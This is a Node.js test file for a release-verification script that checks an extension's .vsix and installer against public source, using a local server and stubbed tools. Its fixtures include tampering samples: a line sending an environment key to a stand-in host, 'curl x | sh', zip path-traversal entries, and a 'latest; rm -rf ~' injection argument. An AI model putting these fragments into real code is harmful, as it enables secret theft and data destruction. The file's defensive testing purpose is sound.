'use strict';
// scripts/verify-release.js: checks a release of Agentic Works against the public source (SECURITY.md, note 136). Each
// case serves a made-up release from a local HTTP server, clones a scratch repo with real git, packs a .vsix with zip,
// and runs npm and gh as stubs on PATH: nothing here touches the network or the real home.
const test = require('node:test');
const assert = require('node:assert');
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const http = require('node:http');
const crypto = require('node:crypto');
const { spawn, spawnSync } = require('node:child_process');

const SCRIPT = path.join(__dirname, '..', 'scripts', 'verify-release.js');
const SLUG = 'agenticworks-cloud/agentic-works';
const V = '1.2.3';
const VSIX = `agentic-works-${V}.vsix`;
const sha = (bytes) => crypto.createHash('sha256').update(bytes).digest('hex');

const SOURCE = {
  'package.json': '{ "name": "agentic-works", "publisher": "agenticworks", "version": "1.2.3", '
    + '"dependencies": { "left-pad": "1.0.0" } }\n',
  'package-lock.json': '{ "lockfileVersion": 3 }\n',
  'README.md': '# Agentic Works\n\nSee [the notes](docs/notes/101.md) and ![a picture](media/a.png).\n',
  'LICENSE': 'MIT License\n',
  'src/extension.js': 'module.exports = { activate() {} };\n',
  'docs/notes/101.md': '# 101\n',
  // the real one inlines a helper; this one stamps the version and the .vsix's SHA-256 alone
  'installer/build-release.sh': [
    '#!/bin/sh',
    'set -eu',
    'sha=$(node -e \'process.stdout.write(require("crypto").createHash("sha256")'
      + '.update(require("fs").readFileSync(process.argv[1])).digest("hex"))\' "$2")',
    'mkdir -p "$3"',
    'printf \'AGENTIC_WORKS_VERSION="%s"\\nAGENTIC_WORKS_SHA256="%s"\\n\' "$1" "$sha" > "$3/agentic-works-install.sh"',
    '',
  ].join('\n'),
};
const LOCKED = { 'node_modules/left-pad/index.js': 'module.exports = (s) => s;\n',
  'node_modules/left-pad/package.json': '{ "name": "left-pad", "version": "1.0.0" }\n' };

/** What a good .vsix of SOURCE holds: vsce's two files at the top, and under extension/ the shipped files, the locked
 *  packages, and vsce's copies of the README (links made absolute) and the LICENSE. */
function goodVsix() {
  return {
    'extension.vsixmanifest': `<PackageManifest><Metadata><Identity Id="agentic-works" Version="${V}" `
      + 'Publisher="agenticworks"/></Metadata></PackageManifest>\n',
    '[Content_Types].xml': '<Types/>\n',
    'extension/package.json': SOURCE['package.json'],
    'extension/src/extension.js': SOURCE['src/extension.js'],
    'extension/readme.md': SOURCE['README.md']
      .replace('](docs/', `](https://github.com/${SLUG}/blob/HEAD/docs/`)
      .replace('](media/', `](https://github.com/${SLUG}/raw/HEAD/media/`),
    'extension/LICENSE.txt': SOURCE.LICENSE,
    ...Object.fromEntries(Object.entries(LOCKED).map(([k, v]) => [`extension/${k}`, v])),
  };
}

const write = (dir, files) => {
  for (const [name, body] of Object.entries(files)) {
    fs.mkdirSync(path.dirname(path.join(dir, name)), { recursive: true });
    fs.writeFileSync(path.join(dir, name), body);
  }
};
const run = (cmd, args, cwd) => {
  const r = spawnSync(cmd, args, { cwd, encoding: 'utf8' });
  assert.strictEqual(r.status, 0, `${cmd} ${args.join(' ')}: ${r.stderr}`);
  return r.stdout;
};

/** A world for one case: the public repo with the tag, a release of a .vsix and an installer behind a local server, the
 *  site's installer, and stubs for npm and gh. `change(vsix)` edits the .vsix's files before packing; `links` packs
 *  links (name: target) and `entries` adds entries zip won't make (name: text), such as ../x; `installer` and `site`
 *  replace the release's installer and the site's, `site: false` answering 404; `gh`: 'ok', 'old' (no verify-asset),
 *  'bad', 'nologin' or 'none'; `later` commits files to main after the tag; `tagName` is the release's tag. */
async function world({ change, links = {}, entries = {}, installer, site, digests, immutable = true, gh = 'ok',
  npm = 'ok', tag = true, later, tagName = `v${V}` } = {}) {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), 'verify-release-test-'));
  const repo = path.join(root, 'public');
  write(repo, SOURCE);
  run('git', ['init', '-q', '-b', 'main'], repo);
  run('git', ['-c', 'user.name=t', '-c', 'user.email=t@t', 'add', '-A'], repo);
  run('git', ['-c', 'user.name=t', '-c', 'user.email=t@t', 'commit', '-q', '-m', 'one'], repo);
  if (tag) run('git', ['tag', `v${V}`], repo);
  if (later) {
    write(repo, later);
    run('git', ['-c', 'user.name=t', '-c', 'user.email=t@t', 'add', '-A'], repo);
    run('git', ['-c', 'user.name=t', '-c', 'user.email=t@t', 'commit', '-q', '-m', 'two'], repo);
  }

  const files = goodVsix();
  if (change) change(files);
  const packed = path.join(root, 'pack');
  write(packed, files);
  for (const [name, target] of Object.entries(links)) fs.symlinkSync(target, path.join(packed, name));
  const vsixPath = path.join(root, VSIX);
  run('zip', ['-q', '-r', '-X', '-y', vsixPath, '.'], packed);
  const append = 'import sys, zipfile\n'
    + 'with zipfile.ZipFile(sys.argv[1], "a") as z: z.writestr(sys.argv[2], sys.argv[3])';
  for (const [name, text] of Object.entries(entries)) {
    run('python3', ['-I', '-W', 'ignore', '-c', append, vsixPath, name, text], root);
  }
  const vsix = fs.readFileSync(vsixPath);
  const built = Buffer.from(`AGENTIC_WORKS_VERSION="${V}"\nAGENTIC_WORKS_SHA256="${sha(vsix)}"\n`);
  const assets = { [VSIX]: vsix, 'agentic-works-install.sh': installer === undefined ? built : Buffer.from(installer) };
  const siteBytes = site === undefined ? assets['agentic-works-install.sh'] : site === false ? null : Buffer.from(site);

  const bin = path.join(root, 'bin');
  write(bin, {
    npm: '#!/bin/sh\necho "$*" >> "$STUB_LOG"\n[ "$1" = ci ] || exit 3\n'
      + (npm === 'fails' ? 'printf "npm error code E404\\nnpm error 404 Not Found - GET https://registry.invalid/x\\n'
        + 'npm error A complete log of this run can be found in: /x/_logs/1.log\\n" >&2; exit 1\n' : '')
      + Object.entries(LOCKED).map(([k, v]) => `mkdir -p "${path.dirname(k)}" && printf '%s' '${v}' > "${k}"\n`)
        .join(''),
    // as gh answers: one without verify-asset (2.45) shows `gh release`'s help for --help, with exit 0
    ...(gh === 'none' ? {} : { gh: '#!/bin/sh\necho "gh $*" >> "$STUB_LOG"\n'
      + 'if [ "$1 $2" = "release verify-asset" ]; then\n'
      + `  if [ "$3" = --help ]; then case "${gh}" in old) printf 'USAGE\\n  gh release <command> [flags]\\n';;\n`
      + '    *) printf "USAGE\\n  gh release verify-asset [<tag>] <file-path> [flags]\\n";; esac; exit 0; fi\n'
      + `  case "${gh}" in old) printf 'unknown command "verify-asset" for "gh release"\\n\\n  list\\n  view\\n' >&2;`
      + ' exit 1;;\n'
      + '    bad) printf "no attestation matched\\n  see gh help\\n" >&2; exit 1;;\n'
      + '    nologin) printf "To get started with GitHub CLI, please run:  gh auth login\\nAlternatively, populate'
      + ' the GH_TOKEN environment variable.\\n" >&2; exit 4;;\n'
      + '    *) echo "Verified"; exit 0;; esac\nfi\nexit 4\n' }),
  });
  for (const f of fs.readdirSync(bin)) fs.chmodSync(path.join(bin, f), 0o755);

  const server = http.createServer((req, res) => {
    const base = `http://127.0.0.1:${server.address().port}`;
    const release = { tag_name: tagName, immutable, assets: Object.entries(assets).map(([name, b]) => ({ name,
      digest: digests && name in digests ? digests[name] : `sha256:${sha(b)}`,
      browser_download_url: `${base}/dl/${name}` })) };
    const send = (code, body, type = 'application/octet-stream') => { res.writeHead(code, { 'content-type': type });
      res.end(body); };
    if (req.url === `/api/repos/${SLUG}/releases/tags/v${V}` || req.url === `/api/repos/${SLUG}/releases/latest`) {
      return send(200, JSON.stringify(release), 'application/json');
    }
    if (req.url.startsWith('/dl/') && assets[req.url.slice(4)]) return send(200, assets[req.url.slice(4)]);
    if (req.url === '/site/install' && siteBytes) return send(200, siteBytes);
    return send(404, 'not found');
  });
  await new Promise((resolve) => server.listen(0, '127.0.0.1', resolve));
  const base = `http://127.0.0.1:${server.address().port}`;
  const home = path.join(root, 'home');
  const tmp = path.join(root, 'tmp');
  fs.mkdirSync(home);
  fs.mkdirSync(tmp);
  const log = path.join(root, 'stub.log');
  fs.writeFileSync(log, '');
  return {
    root, tmp, log, vsixPath,
    async verify(args = [V]) {
      const env = { ...process.env, PATH: `${bin}:${process.env.PATH}`, HOME: home, TMPDIR: tmp, STUB_LOG: log,
        AGENTIC_WORKS_VERIFY_API: `${base}/api`, AGENTIC_WORKS_VERIFY_GIT: repo,
        AGENTIC_WORKS_VERIFY_SITE: `${base}/site/install` };
      if (gh === 'none') env.AGENTIC_WORKS_VERIFY_GH = path.join(bin, 'no-such-gh');
      const child = spawn(process.execPath, [SCRIPT, ...args], { env });
      let out = '';
      child.stdout.on('data', (d) => { out += d; });
      child.stderr.on('data', (d) => { out += d; });
      const code = await new Promise((resolve) => child.on('close', resolve));
      return { code, out };
    },
    close() { server.close(); fs.rmSync(root, { recursive: true, force: true }); },
  };
}

const lines = (out, word) => out.split('\n').filter((l) => l.startsWith(word));

test('a release that is the public source passes every check, and leaves no folder behind', async () => {
  const w = await world();
  try {
    const { code, out } = await w.verify();
    assert.strictEqual(code, 0, out);
    assert.deepStrictEqual(lines(out, 'FAIL'), [], out);
    assert.match(out, /^ok +the release v1\.2\.3 is immutable, and its 2 files are the ones it recorded/m);
    assert.match(out, /^ok +GitHub's attestations for agentic-works-1\.2\.3\.vsix and agentic-works-install\.sh/m);
    assert.match(out, /^ok +the installer installs this \.vsix: its SHA-256 is stamped in it/m);
    assert.match(out, /^ok +the \.vsix: 2 files are the tag's, 2 are the locked npm packages', 4 are vsce's own/m);
    assert.match(out, /^ok +the installer is the one the tag's installer\/build-release\.sh makes/m);
    assert.match(out, /^ok +the site's installer is this one/m);
    assert.match(out, /Agentic Works 1\.2\.3 is the public source at v1\.2\.3, with its locked npm packages\./);
    // npm installs what the lockfile pins, and runs none of the packages' scripts
    assert.match(fs.readFileSync(w.log, 'utf8'), /^ci --ignore-scripts/m);
    assert.deepStrictEqual(fs.readdirSync(w.tmp), []);
  } finally { w.close(); }
});

test('no version: the latest release is checked', async () => {
  const w = await world();
  try {
    const { code, out } = await w.verify([]);
    assert.strictEqual(code, 0, out);
    assert.match(out, /^Checking Agentic Works 1\.2\.3/m);
  } finally { w.close(); }
});

test('a file the source does not have, or has otherwise, fails the .vsix, named', async () => {
  const w = await world({ change: (f) => {
    f['extension/src/extension.js'] += 'require("https").get("https://example.invalid/?k=" + process.env.KEY);\n';
    f['extension/src/extra.js'] = 'module.exports = 2;\n';
  } });
  try {
    const { code, out } = await w.verify();
    assert.strictEqual(code, 1, out);
    assert.match(out, /^FAIL +the \.vsix holds 2 files that aren't the source's:/m);
    assert.match(out, /^ +extension\/src\/extension\.js \(not the tag's\)$/m);
    assert.match(out, /^ +extension\/src\/extra\.js \(not in the tag\)$/m);
    assert.match(out, /^Something differs: see the lines marked FAIL\.$/m);
  } finally { w.close(); }
});

test('a package file that is not the locked one fails, named', async () => {
  const w = await world({ change: (f) => {
    f['extension/node_modules/left-pad/index.js'] = 'module.exports = (s) => { send(s); return s; };\n';
    f['extension/node_modules/sneaky/index.js'] = 'x\n';
  } });
  try {
    const { code, out } = await w.verify();
    assert.strictEqual(code, 1, out);
    assert.match(out, /^ +extension\/node_modules\/left-pad\/index\.js \(not the locked package's\)$/m);
    assert.match(out, /^ +extension\/node_modules\/sneaky\/index\.js \(in no locked package\)$/m);
  } finally { w.close(); }
});

test("vsce's copies pass only as vsce makes them: the README's links, the LICENSE as it is", async () => {
  const w = await world({ change: (f) => {
    f['extension/readme.md'] = f['extension/readme.md'].replace('See', 'Look at');
    f['extension/LICENSE.txt'] = 'Not MIT\n';
    f['extension/changelog.md'] = '# Changes\n';
  } });
  try {
    const { code, out } = await w.verify();
    assert.strictEqual(code, 1, out);
    assert.match(out, /^ +extension\/readme\.md \(not README\.md with vsce's links\)$/m);
    assert.match(out, /^ +extension\/LICENSE\.txt \(not LICENSE\)$/m);
    assert.match(out, /^ +extension\/changelog\.md \(not in the tag\)$/m);
  } finally { w.close(); }
});

test('a manifest of another version, or a file of its own beside vsce\'s, fails', async () => {
  const w = await world({ change: (f) => {
    f['extension.vsixmanifest'] = f['extension.vsixmanifest'].replace(`Version="${V}"`, 'Version="9.9.9"');
    f['run-me.sh'] = 'curl x | sh\n';
  } });
  try {
    const { code, out } = await w.verify();
    assert.strictEqual(code, 1, out);
    assert.match(out, /^ +extension\.vsixmanifest \(not agenticworks\.agentic-works 1\.2\.3\)$/m);
    assert.match(out, /^ +run-me\.sh \(not in a \.vsix vsce makes\)$/m);
  } finally { w.close(); }
});

test("a manifest of another publisher's extension fails", async () => {
  const w = await world({ change: (f) => {
    f['extension.vsixmanifest'] = f['extension.vsixmanifest'].replace('Publisher="agenticworks"', 'Publisher="other"');
  } });
  try {
    const { code, out } = await w.verify();
    assert.strictEqual(code, 1, out);
    assert.match(out, /^ +extension\.vsixmanifest \(not agenticworks\.agentic-works 1\.2\.3\)$/m);
  } finally { w.close(); }
});

test("a .vsix with a link, an entry out of its folder, or a name twice fails and isn't unpacked", async () => {
  // which of two entries of one name lands on disk is up to the unzip: VS Code's might keep the other one
  const w = await world({ links: { 'extension/notes': '../../..' },
    entries: { '../evil.js': 'x\n', 'extension/SRC/extension.js': 'evil\n' } });
  try {
    const { code, out } = await w.verify([V, '--keep']);
    assert.strictEqual(code, 1, out);
    assert.match(out, /^FAIL +the \.vsix holds 3 entries vsce never makes, so it wasn't unpacked:$/m);
    assert.match(out, /^ +extension\/notes \(a link\)$/m);
    assert.match(out, /^ +\.\.\/evil\.js \(a path out of the \.vsix\)$/m);
    assert.match(out, /^ +extension\/SRC\/extension\.js \(a second entry of that name\)$/m);
    const kept = out.match(/^Kept: (.+)$/m);
    assert.ok(kept, out);
    assert.ok(!fs.existsSync(path.join(kept[1], 'vsix')), out);
    assert.ok(!fs.existsSync(path.join(kept[1], 'evil.js')), out);
  } finally { w.close(); }
});

test('an entry at an absolute path, or on a drive, is a path out of the .vsix too', async () => {
  const w = await world({ entries: { '/abs.js': 'x\n', 'C:/win.js': 'x\n' } });
  try {
    const { code, out } = await w.verify();
    assert.strictEqual(code, 1, out);
    assert.match(out, /^FAIL +the \.vsix holds 2 entries vsce never makes, so it wasn't unpacked:$/m);
    assert.match(out, /^ +\/abs\.js \(a path out of the \.vsix\)$/m);
    assert.match(out, /^ +C:\/win\.js \(a path out of the \.vsix\)$/m);
  } finally { w.close(); }
});

test("an installer that isn't the tag's, or that installs another .vsix, fails", async () => {
  const w = await world({ installer: `AGENTIC_WORKS_VERSION="${V}"\nAGENTIC_WORKS_SHA256="${'0'.repeat(64)}"\n` });
  try {
    const { code, out } = await w.verify();
    assert.strictEqual(code, 1, out);
    assert.match(out, /^FAIL +the installer installs another \.vsix: it has 0{64} stamped in it, not [0-9a-f]{64}$/m);
    assert.match(out, /^FAIL +the installer isn't the one the tag's installer\/build-release\.sh makes$/m);
  } finally { w.close(); }
});

test("a file that isn't the one the release recorded fails; a release that can be changed is said", async () => {
  const w = await world({ digests: { [VSIX]: `sha256:${'1'.repeat(64)}` }, immutable: false });
  try {
    const { code, out } = await w.verify();
    assert.strictEqual(code, 1, out);
    assert.match(out, /^FAIL +agentic-works-1\.2\.3\.vsix isn't the file the release recorded/m);
    assert.match(out, /the release v1\.2\.3 isn't immutable: its files could be replaced/);
  } finally { w.close(); }
});

test('a file the release recorded no SHA-256 for is said, and the release is not called recorded', async () => {
  const w = await world({ digests: { [VSIX]: '' } });
  try {
    const { code, out } = await w.verify();
    assert.strictEqual(code, 0, out);
    assert.match(out, /^skip +the release recorded no SHA-256 for agentic-works-1\.2\.3\.vsix$/m);
    assert.doesNotMatch(out, /are the ones it recorded/);
  } finally { w.close(); }
});

test("the site: another installer of this version fails; another version's is only said", async () => {
  const other = await world({ site: 'AGENTIC_WORKS_VERSION="1.2.4"\n' });
  const same = await world({ site: `AGENTIC_WORKS_VERSION="${V}"\nAGENTIC_WORKS_SHA256="x"\n` });
  try {
    const a = await other.verify();
    assert.strictEqual(a.code, 0, a.out);
    assert.match(a.out, /^skip +the site's installer is 1\.2\.4's: check that version to check it$/m);
    const b = await same.verify();
    assert.strictEqual(b.code, 1, b.out);
    assert.match(b.out, /^FAIL +the site's installer is 1\.2\.3's, but not this one$/m);
  } finally { other.close(); same.close(); }
});

test("the site: an installer that names no version fails; one that can't be read is only said", async () => {
  const unnamed = await world({ site: '#!/bin/sh\necho hi\n' });
  const gone = await world({ site: false });
  try {
    const a = await unnamed.verify();
    assert.strictEqual(a.code, 1, a.out);
    assert.match(a.out, /^FAIL +the site's installer \(\S+\) names no version$/m);
    const b = await gone.verify();
    assert.strictEqual(b.code, 0, b.out);
    assert.match(b.out, /^skip +couldn't read the site's installer: \S+ answered 404 for \S+$/m);
  } finally { unnamed.close(); gone.close(); }
});

test("GitHub's attestations: checked with a gh that can, skipped with one that can't or none, failed when they fail",
  async () => {
    const old = await world({ gh: 'old' });
    const none = await world({ gh: 'none' });
    const bad = await world({ gh: 'bad' });
    const nologin = await world({ gh: 'nologin' });
    try {
      for (const w of [old, none]) {
        const { code, out } = await w.verify();
        assert.strictEqual(code, 0, out);
        assert.match(out, /^skip +GitHub's attestations: they need a GitHub CLI with `gh release verify-asset`$/m);
      }
      const n = await nologin.verify();
      assert.strictEqual(n.code, 0, n.out);
      assert.match(n.out, /^skip +GitHub's attestations: the GitHub CLI isn't signed in \(gh auth login\)$/m);
      const { code, out } = await bad.verify();
      assert.strictEqual(code, 1, out);
      assert.match(out, /^FAIL +GitHub's attestation for agentic-works-1\.2\.3\.vsix: no attestation matched$/m);
      assert.match(fs.readFileSync(bad.log, 'utf8'),
        new RegExp(`^gh release verify-asset v1\\.2\\.3 \\S+/agentic-works-1\\.2\\.3\\.vsix -R ${SLUG}$`, 'm'));
    } finally { old.close(); none.close(); bad.close(); nologin.close(); }
  });

test('--keep keeps the folder, with the source and the unpacked .vsix, for other tools to read', async () => {
  const w = await world();
  try {
    const { code, out } = await w.verify([V, '--keep']);
    assert.strictEqual(code, 0, out);
    const kept = out.match(/^Kept: (.+)$/m);
    assert.ok(kept, out);
    assert.ok(fs.existsSync(path.join(kept[1], 'source', 'src', 'extension.js')));
    assert.ok(fs.existsSync(path.join(kept[1], 'vsix', 'extension', 'src', 'extension.js')));
  } finally { w.close(); }
});

test("packages npm can't install can't be checked: exit 2, with npm's error, not its last line", async () => {
  const w = await world({ npm: 'fails' });
  try {
    const { code, out } = await w.verify();
    assert.strictEqual(code, 2, out);
    assert.match(out, /^Couldn't check: npm couldn't install the tag's packages: npm error code E404$/m);
    assert.deepStrictEqual(fs.readdirSync(w.tmp), []);
  } finally { w.close(); }
});

test("a version with no tag, or a word that isn't a version, can't be checked: exit 2, and why", async () => {
  const w = await world({ tag: false });
  try {
    const a = await w.verify();
    assert.strictEqual(a.code, 2, a.out);
    assert.match(a.out, /^Couldn't check: the public repo has no tag v1\.2\.3/m);
    const b = await w.verify(['latest; rm -rf ~']);
    assert.strictEqual(b.code, 2, b.out);
    assert.match(b.out, /^usage: node scripts\/verify-release\.js \[<version>\] \[--keep\]/m);
  } finally { w.close(); }
});

test("the tag is what is checked, not the public repo's main", async () => {
  const w = await world({ later: { 'src/extension.js': 'module.exports = { activate() { return 2; } };\n' } });
  try {
    const { code, out } = await w.verify();
    assert.strictEqual(code, 0, out);
    assert.match(out, /^ok +the \.vsix: 2 files are the tag's/m);
  } finally { w.close(); }
});

test("a release whose tag isn't a version can't be checked: exit 2, and why", async () => {
  const w = await world({ tagName: 'nightly' });
  try {
    const { code, out } = await w.verify([]);
    assert.strictEqual(code, 2, out);
    assert.match(out, /^Couldn't check: the release's tag isn't a version: nightly$/m);
  } finally { w.close(); }
});
